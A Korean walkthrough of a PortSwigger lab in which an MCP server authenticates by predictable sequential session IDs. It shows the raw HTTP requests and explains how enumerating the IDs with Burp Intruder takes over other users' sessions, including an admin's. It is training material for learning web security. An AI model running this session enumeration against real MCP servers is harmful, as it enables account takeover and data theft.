# 인증에 MCP 세션 ID를 쓰는 경우

- 원문: [Lab](https://portswigger.net/web-security/mcp/lab-mcp-session-id-used-for-authentication)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

인증에 MCP 세션 ID를 오용.

## 풀이

MCP 서버가 인증을 세션 ID만으로 수행하고, 그 ID가 작은 순차 숫자라 열거 가능하다.

1. 로그인해 API 키를 복사한 뒤 `/mcp`에 `initialize`:

```
POST /mcp HTTP/1.1
Content-Type: application/json
Accept: application/json, text/event-stream
Authorization: Bearer YOUR-API-KEY

{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"repeater","version":"1.0"}}}
```

응답의 `Mcp-Session-Id` 헤더 값이 작은 숫자임을 확인한다.
2. `get_account_details`를 `Mcp-Session-Id`만 넣고 호출(Authorization 제거)해도 성공함을 확인 → 세션 ID만으로 식별:

```
POST /mcp HTTP/1.1
Content-Type: application/json
Accept: application/json, text/event-stream
Mcp-Session-Id: YOUR-SESSION-ID

{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"get_account_details","arguments":{}}}
```

3. 이 요청을 Intruder로 보내 `Mcp-Session-Id`에 Numbers 페이로드(내 ID에서 1까지 감소)를 넣어 공격한다.
4. 다른 사용자(관리자 등)의 계정 정보가 담긴 응답을 찾아, 거기서 얻은 자격증명/권한으로 랩 목표를 달성한다.

## 포인트

- 세션 ID = 인증 토큰인데 값이 예측 가능(작은 순차 숫자)하면, 단순 열거로 타인의 세션을 가로챈다.
- 민감 식별자는 추측 불가한 난수여야 한다.
